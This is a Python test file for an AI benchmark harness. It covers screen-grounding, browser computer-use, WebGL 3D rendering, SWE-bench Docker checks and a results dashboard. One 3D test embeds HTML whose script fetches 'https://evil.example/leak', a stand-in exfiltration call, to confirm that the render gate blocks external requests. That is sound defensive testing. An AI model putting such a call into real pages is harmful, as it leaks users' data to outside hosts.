"""Tests for ScreenSpot-Pro, Browser CUA Gym, 3D WebGL render gate, AA-3D, and SWE-bench Verified."""
from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

import httpx

from benchmarks.suites import GAMBIT_CATALOG, computer_use, docker_sandbox, visual_coding
from dashboard.orchestrator import PRESETS, STAGES, build_stage_command
from dashboard.server import DashboardServerHandle


class TestComputerUseAnd3D(unittest.TestCase):
    def test_screenspot_parser_grader_and_stratification(self) -> None:
        pos, neg = computer_use.self_check_screenspot_pro()
        self.assertTrue(pos)
        self.assertTrue(neg)
        pool = []
        for grp in computer_use._SCREENSPOT_GROUPS:
            for i in range(12):
                pool.append({
                    "id": f"{grp}_{i}",
                    "img_filename": f"{grp}/img_{i}.png",
                    "instruction": "click ok",
                    "img_size": [3840, 2160],
                    "bbox": [100, 100, 200, 200],
                    "group": grp,
                    "application": f"app_{i % 3}",
                    "ui_type": "icon" if i % 2 == 0 else "text",
                })
        picked = computer_use._stratify_screenspot(pool, 60)
        self.assertEqual(len(picked), 60)
        groups_cnt: dict[str, int] = {}
        for r in picked:
            groups_cnt[r["group"]] = groups_cnt.get(r["group"], 0) + 1
        self.assertEqual(set(groups_cnt.values()), {10})

    def test_browser_cua_screenshot_pruning_and_all_6_families_real_playwright(self) -> None:
        msgs = [
            {"role": "system", "content": "sys"},
            {"role": "user", "content": [{"type": "text", "text": "t1"}, {"type": "image_url", "image_url": {"url": "data:image/png;base64,A"}}]},
            {"role": "user", "content": [{"type": "text", "text": "t2"}, {"type": "image_url", "image_url": {"url": "data:image/png;base64,B"}}]},
            {"role": "user", "content": [{"type": "text", "text": "t3"}, {"type": "image_url", "image_url": {"url": "data:image/png;base64,C"}}]},
        ]
        pruned = computer_use._prune_old_screenshots(msgs, keep_last=2)
        self.assertIsInstance(pruned[1]["content"], str)
        self.assertIn("[earlier screenshot omitted]", pruned[1]["content"])
        self.assertIsInstance(pruned[2]["content"], list)
        self.assertIsInstance(pruned[3]["content"], list)

        pos, neg = computer_use.self_check_browser_cua_re()
        self.assertTrue(pos)
        self.assertTrue(neg)

    def test_aa_3d_real_webgl_render_gate_and_negative_controls(self) -> None:
        pos, neg = visual_coding.self_check_aa_3d_re()
        self.assertTrue(pos)
        self.assertTrue(neg)

        # Blocked non-whitelisted external request fails verification
        ext_html = (
            "<!DOCTYPE html><html><body style='margin:0'><canvas width='1280' height='720'></canvas>"
            "<script>fetch('https://evil.example/leak').catch(()=>{});"
            "function a(){requestAnimationFrame(a);}a();</script></body></html>"
        )
        ok_ext, reason_ext, _, m_ext = visual_coding._render_verify_3d_html(ext_html)
        self.assertFalse(ok_ext)
        self.assertTrue(reason_ext.startswith("blocked_external_requests"))
        self.assertGreater(m_ext.get("blocked_external_requests", 0), 0)

        # Optional VLM judge rubric integration on saved PNGs
        with tempfile.TemporaryDirectory() as td:
            vis = Path(td) / "visuals"
            out_dir = vis / "aa_3d_re"
            out_dir.mkdir(parents=True)
            fake_cand = mock.MagicMock()
            fake_cand.effective_max_tokens.return_value = 4096
            fake_cand.chat.return_value = {"content": visual_coding._OFFLINE_WEBGL_CUBE_HTML, "finish_reason": "stop", "completion_tokens": 200, "leaks": 0}
            fake_judge = mock.MagicMock()
            fake_judge.model = "vision-judge"
            fake_judge.effective_max_tokens.return_value = 512
            fake_judge.chat.return_value = {"content": '{"criteria":[true,true,true,false],"notes":"clean"}'}
            with (
                mock.patch.object(visual_coding, "AA_3D_TASKS", visual_coding.AA_3D_TASKS[:1]),
                mock.patch.dict(GAMBIT_CATALOG["aa_3d_re"], {"fast_n": 1}),
                mock.patch.object(visual_coding, "_check_aa3d_world_detailed", return_value=(True, "", False)),
            ):
                res = visual_coding.run_aa_3d_re(fake_cand, fast=True, visuals_dir=vis, judge_client=fake_judge, render_verify=True)
            self.assertEqual(res["summary"]["state"], "scored")
            row = res["rows"][0]
            self.assertEqual(row["visual_quality_pct"], 75.0)
            self.assertEqual(row["status"], "pass")
            self.assertTrue((vis / row["preview_artifact"]).is_file())
            self.assertTrue((vis / row["orbit_artifact"]).is_file())
            self.assertTrue((vis / row["zoom_artifact"]).is_file())

    def test_swebench_verified_docker_helpers_and_verdicts(self) -> None:
        pos, neg = docker_sandbox.self_check_swebench_verified_docker()
        self.assertTrue(pos)
        self.assertTrue(neg)

    def test_dashboard_serves_png_visuals_and_new_preset(self) -> None:
        self.assertIn("computer_use_and_3d", PRESETS)
        self.assertEqual(len(STAGES), 46)
        with tempfile.TemporaryDirectory() as td:
            rd = Path(td)
            cmd, _ = build_stage_command(
                "browser_cua_re",
                {"model": "m", "pack": "p", "wave": "w1", "provider": "openai", "auth_mode": "api_key", "options": {"effort": "low", "concurrency": 8}},
                {"id": "openai"},
                rd,
                rd / "p.jsonl",
            )
            self.assertEqual(cmd[cmd.index("--concurrency") + 1], "2")

        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            with DashboardServerHandle(
                rigs_path=tmp / "rigs.json",
                dotenv_path=tmp / ".env",
                db_path=tmp / "state.db",
                runs_root=tmp / "runs",
            ) as base_url, httpx.Client(base_url=base_url, trust_env=False, timeout=10.0) as client:
                # Seed a run with HTML + hero/orbit/zoom PNGs and a browser_cua_re final PNG
                from dashboard import state as dash_state

                rdir = tmp / "runs" / "rvis"
                d3 = rdir / "visuals" / "aa_3d_re"
                d3.mkdir(parents=True)
                (d3 / "scene1.html").write_text("<html></html>", encoding="utf-8")
                png_sig = b"\x89PNG\r\n\x1a\n" + b"\x00" * 16
                (d3 / "scene1_hero.png").write_bytes(png_sig)
                (d3 / "scene1_orbit.png").write_bytes(png_sig)
                (d3 / "scene1_zoom.png").write_bytes(png_sig)
                (rdir / "aa_3d_re.json").write_text(json.dumps({
                    "rows": [{"id": "scene1", "title": "Scene One", "status": "pass", "render_fps": 60.0, "orbit_diff": 12.5, "visual_quality_pct": 75.0}]
                }), encoding="utf-8")
                dcua = rdir / "visuals" / "browser_cua_re"
                dcua.mkdir(parents=True)
                (dcua / "cua_admin_01_final.png").write_bytes(png_sig)

                st = dash_state.DashboardStore(tmp / "state.db")
                try:
                    st.create_run({
                        "id": "rvis", "rig_id": "n1", "model": "m", "pack": "p", "wave": "w1",
                        "preset": "computer_use_and_3d", "stages": ["aa_3d_re"], "provider": "local",
                        "auth_mode": "none", "transport": "http-v1", "status": "done", "run_dir": str(rdir),
                    })
                finally:
                    st.close()

                vis_res = client.get("/api/runs/rvis/visuals").json()["items"]
                d3_item = next(x for x in vis_res if x["id"] == "scene1")
                self.assertEqual(d3_item["render_fps"], 60.0)
                self.assertIn("preview_url", d3_item)
                self.assertIn("orbit_url", d3_item)
                self.assertIn("zoom_url", d3_item)
                png_r = client.get(d3_item["preview_url"])
                self.assertEqual(png_r.status_code, 200)
                self.assertEqual(png_r.headers["content-type"], "image/png")
                cua_item = next(x for x in vis_res if x["stage"] == "browser_cua_re")
                self.assertEqual(cua_item["kind"], "screenshot")

    def test_browser_cua_forwards_reasoning_details_and_normalizes_tool_calls(self) -> None:
        import copy

        seen_calls: list[list[dict]] = []
        rd = [{"type": "thinking", "thinking": "check button position", "signature": "sig-123"}]
        replies = [
            {
                "content": "",
                "finish_reason": "tool_calls",
                "reasoning_details": rd,
                "tool_calls": [
                    {"id": "", "type": "function", "function": {"name": "click", "arguments": {"x": 500, "y": 500}}},
                    {"id": "call_1", "type": "function", "function": {"name": "press_key", "arguments": {"key": "Tab"}}},
                ],
                "prompt_tokens": 100,
                "completion_tokens": 20,
                "leaks": 0,
            },
            {
                "content": "done",
                "finish_reason": "tool_calls",
                "tool_calls": [
                    {"id": "fin_1", "type": "function", "function": {"name": "finish", "arguments": "{}"}},
                ],
                "prompt_tokens": 110,
                "completion_tokens": 10,
                "leaks": 0,
            },
        ]

        fake_client = mock.MagicMock()
        fake_client.send_template_kwargs = False
        fake_client.provider = "anthropic"
        fake_client.effective_max_tokens.return_value = 16384

        def _fake_chat(msgs, **_kwargs):
            seen_calls.append(copy.deepcopy(msgs))
            return replies[len(seen_calls) - 1]

        fake_client.chat.side_effect = _fake_chat
        task = computer_use.BROWSER_CUA_TASKS[0]
        row = computer_use._run_cua_episode(fake_client, task)
        self.assertEqual(row["turns"], 2)
        self.assertEqual(len(seen_calls), 2)
        asst_turn1 = seen_calls[1][2]
        self.assertEqual(asst_turn1["role"], "assistant")
        self.assertIsNone(asst_turn1["content"])
        self.assertEqual(asst_turn1["reasoning_details"], rd)
        tc_ids = [tc["id"] for tc in asst_turn1["tool_calls"]]
        self.assertEqual(len(set(tc_ids)), 2)
        self.assertTrue(all(tc_ids))
        for tc in asst_turn1["tool_calls"]:
            self.assertIsInstance(tc["function"]["arguments"], str)
            self.assertIsInstance(json.loads(tc["function"]["arguments"]), dict)
        tool_msg_ids = [m["tool_call_id"] for m in seen_calls[1][3:5]]
        self.assertEqual(tool_msg_ids, tc_ids)


if __name__ == "__main__":
    unittest.main()
